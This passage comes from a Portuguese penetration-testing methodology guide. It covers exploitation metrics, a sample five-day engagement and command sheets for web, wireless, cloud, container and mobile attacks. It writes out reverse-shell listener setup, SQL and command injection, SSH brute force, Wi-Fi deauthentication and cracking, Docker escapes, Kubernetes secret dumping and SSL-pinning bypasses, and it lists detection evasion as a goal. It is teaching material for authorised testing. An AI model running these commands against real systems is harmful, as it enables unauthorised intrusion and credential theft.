| Métrica | Meta | Descrição |
|---------|------|-----------|
| Vulnerabilidades exploradas | 100% das críticas | Confirmação de exploração |
| Shells obtidos | >90% dos alvos | Acesso não autorizado |
| Payloads funcionais | 100% testados | Validação completa |
| Evidências coletadas | 100% das explorações | Provas concretas |
| Tempo de exploração | <24h por vulnerabilidade | Eficiência |

### 15.2 Métricas Qualitativas

| Métrica | Critério |
|---------|----------|
| Qualidade das evidências | Provas concretas e reproduzíveis |
| Profundidade da exploração | Acesso completo obtido |
| Não-deteção | Exploração sem alertas |
| Documentação | Logs e comandos completos |

### 15.3 Indicadores de Problema

| Indicador | Status | Ação |
|-----------|--------|------|
| Baixa taxa de sucesso | Crítico | Revisar payloads |
| Muitos falsos positivos | Alto | Validar manualmente |
| Detecção frequente | Médio | Melhorar evasão |
| Falta de evidências | Baixo | Melhorar documentação |

---

## 16. Cenários Reais de Exploração

### 16.1 Exemplo de Engajamento Completo

#### Contexto
- **Cliente**: Empresa de e-commerce (500 funcionários)
- **Escopo**: Aplicações web, APIs, infraestrutura cloud
- **Objetivo**: Confirmar exploração de vulnerabilidades críticas

#### Fase 4 - Exploração (5 dias)

**Dia 1: Preparação**
```bash
# Configurar listener
msfconsole -q
use exploit/multi/handler
set payload linux/x86/shell/reverse_tcp
set LHOST 192.168.1.100
set LPORT 4444
exploit -j
```

**Dia 2: Exploração Web**
```bash
# SQL Injection
sqlmap -u "http://target.com/page?id=1" --os-shell

# Command Injection
commix -u "http://target.com/page?cmd=id"

# File Upload
# Upload de shell reversa
```

**Dia 3: Exploração de Infraestrutura**
```bash
# SSH Brute Force
hydra -l admin -P /usr/share/wordlists/rockyou.txt target.com ssh

# SMB
msfconsole -q
use exploit/windows/smb/psexec
set RHOST target.com
set SMBUser admin
set SMBPass password
exploit
```

**Dia 4: Exploração de Cloud**
```bash
# AWS
pacu
> console_setup
> iam__enum_users_roles_policies_groups
> s3__bucket_finder

# Azure
az ad user list --query "[?adminConsentedAppIds]!=null"
```

**Dia 5: Consolidação**
```bash
# Organizar evidências
# Documentar explorações
# Preparar relatório
```

#### Resultados da Exploração
- 12 vulnerabilidades exploradas com sucesso
- 8 shells obtidos (5 Linux, 3 Windows)
- 3 acessos cloud obtidos
- 100% de evidências documentadas

#### Lições Aprendidas
1. **Preparação é crucial** - Listener configurado antes de explorações
2. **Validação manual** - Ferramentas automáticas geram falsos positivos
3. **Evidências** - Documentar cada passo da exploração
4. **Ética** - Não causar danos ao sistema

### 16.2 Casos Reais de Exploração (Anônimos)

#### Caso 1: Instituição Financeira
- **Desafio**: Sistema legado com vulnerabilidades críticas
- **Resultado**: Acesso completo ao sistema bancário
- **Impacto**: Correção preveniu fraude de R$ 10M
- **Lições**: Sistemas legados são frequentemente esquecidos

#### Caso 2: Startup Fintech
- **Desafio**: API banking com vulnerabilidades de autenticação
- **Resultado**: Acesso a dados de 100K clientes
- **Impacto**: Correção preveniu vazamento massivo
- **Lições**: APIs requerem testes específicos

#### Caso 3: Hospital
- **Desafio**: Rede com dispositivos IoT médicos
- **Resultado**: Acesso a dispositivos críticos
- **Impacto**: Segurança de pacientes garantida
- **Lições**: IoT médico requer conhecimento especializado

#### Caso 4: E-commerce
- **Desafio**: Black Friday iminente
- **Resultado**: 15 vulnerabilidades exploradas
- **Impacto**: Zero downtime durante evento
- **Lições**: Pentest preventivo é essencial

#### Caso 5: Empresa de Tecnologia
- **Desafio**: Migração de cloud (on-premise para AWS)
- **Resultado**: Acesso a recursos cloud críticos
- **Impacto**: Política de segurança cloud revisada
- **Lições**: Cloud security requer conhecimento específico

---

## 17. Fases Intermediárias de Exploração

### 17.1 Wireless Exploitation

#### Técnicas
- **WiFi Cracking** - Quebra de senhas WiFi
- **Evil Twin Attacks** - Ataques de ponto falso
- **Rogue AP** - Ponto de acesso não autorizado
- **Man-in-the-Middle** - Ataques MITM sem fio

#### Ferramentas
- **Aircrack-ng** - Suite completa de auditing WiFi
- **Reaver** - Ataque WPS
- **Fern Wifi Cracker** - GUI para auditing WiFi
- **Wifite** - Auditoria automatizada
- **Fluxion** - Ataques de phishing WiFi

#### Comandos Úteis
```bash
# Modo monitor
airmon-ng start wlan0

# Captura de handshake
airodump-ng -c 6 --bssid AP:MA:CA:DD:RE:SS -w capture wlan0mon

# Ataque de handshake
aireplay-ng -0 5 -a AP:MA:CA:DD:RE:SS wlan0mon

# Quebra de senha
aircrack-ng -w wordlist.txt capture-01.cap
```

### 17.2 Social Engineering Exploitation

#### Técnicas
- **Phishing** - Engenharia social via email
- **Vishing** - Engenharia social via voz
- **Pretexting** - Criação de pretextos
- **Baiting** - Iscas físicas ou digitais

#### Ferramentas
- **Gophish** - Framework de phishing
- **SET** - Social Engineering Toolkit
- **Evilginx2** - Phishing avançado
- **King Phisher** - Campanhas de phishing
- **Zphisher** - Phishing automatizado

#### Fluxo de Trabalho
```bash
# 1. Configuração de campanha
# Criar domínio相似, template de email

# 2. Envio
# Enviar emails personalizados

# 3. Coleta de dados
# Monitorar cliques, credenciais capturadas

# 4. Relatório
# Taxa de sucesso, lições aprendidas
```

### 17.3 Fuzzing Exploitation

#### Técnicas
- **Buffer Overflow** - Desbordamento de buffer
- **Format String** - Ataques de formato de string
- **Heap Spraying** - Pulverização de heap
- **Return Oriented Programming** - ROP

#### Ferramentas
- **Pwntools** - Framework de exploit development
- **ROPgadget** - Gadgets para ROP
- **Radare2** - Framework de engenharia reversa
- **GDB** - Debugger GNU
- **PEDA** - GDB Enhanced Features

#### Comandos Úteis
```bash
# Buffer overflow
python -c 'print "A"*1000' | ./vulnerable_program

# ROPgadget
ROPgadget --binary vulnerable_program

# GDB
gdb -q vulnerable_program
```

### 17.4 Cloud Exploitation Detalhado

#### AWS Exploitation
```bash
# Pacu - Exploração AWS
pacu
> console_setup
> iam__enum_users_roles_policies_groups
> s3__bucket_finder
> ec2__enum

# Stratus Red Team
stratus status
stratus detonate aws.credential-access.sts-get-session-token
```

#### Azure Exploitation
```bash
# AADInternals
Install-AADInternals
Get-AADIntLoginInformation -Domain target.com
Get-AADIntResetPassword -UserPrincipalName user@target.com

# ROADtools
roadrecon auth --client-id id --client-secret secret
roadrecon gather
roadrecon gui
```

#### GCP Exploitation
```bash
# Exploração de Storage
gsutil cp file gs://bucket-name/
gsutil -m cp -r . gs://bucket-name/

# Exploração de Compute
gcloud compute instances add-metadata instance-name --metadata-from-file=startup-script=startup.sh
```

### 17.5 Container Exploitation Detalhado

#### Docker Exploitation
```bash
# Verificar se está em container
cat /proc/1/cgroup
ls -la /.dockerenv

# Escape de container
# Método 1: Mount do host
docker run -v /:/host -it ubuntu chroot /host

# Método 2: Acesso a Docker socket
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host
```

#### Kubernetes Exploitation
```bash
# Exploração de API Server
kubectl get secrets --all-namespaces
kubectl get serviceaccounts --all-namespaces

# Exploração de kubelet
kubeletctl scan -i node-ip

# Exploração de pods
kubectl exec -it pod-name -- /bin/sh
```

### 17.6 Mobile Exploitation Detalhado

#### Android Exploitation
```bash
# Frida - Hook de funções
frida -U -l hook.js com.package.name

# Frida - Bypass de root detection
frida -U -l root_bypass.js com.package.name

# Frida - Bypass de SSL pinning
frida -U -l ssl_bypass.js com.package.name

# Objection - Exploração
objection -g com.package.name explore
> android hooking list activities
> android hooking list classes
```

#### iOS Exploitation
```bash
# Frida - Hook de funções
frida -U -l hook.js com.package.name

# Frida - Bypass de jailbreak detection
frida -U -l jailbreak_bypass.js com.package.name

# Frida - Bypass de SSL pinning
frida -U -l ssl_bypass.js com.package.name

# Objection - Exploração
objection -g com.package.name explore
> ios hooking list classes
```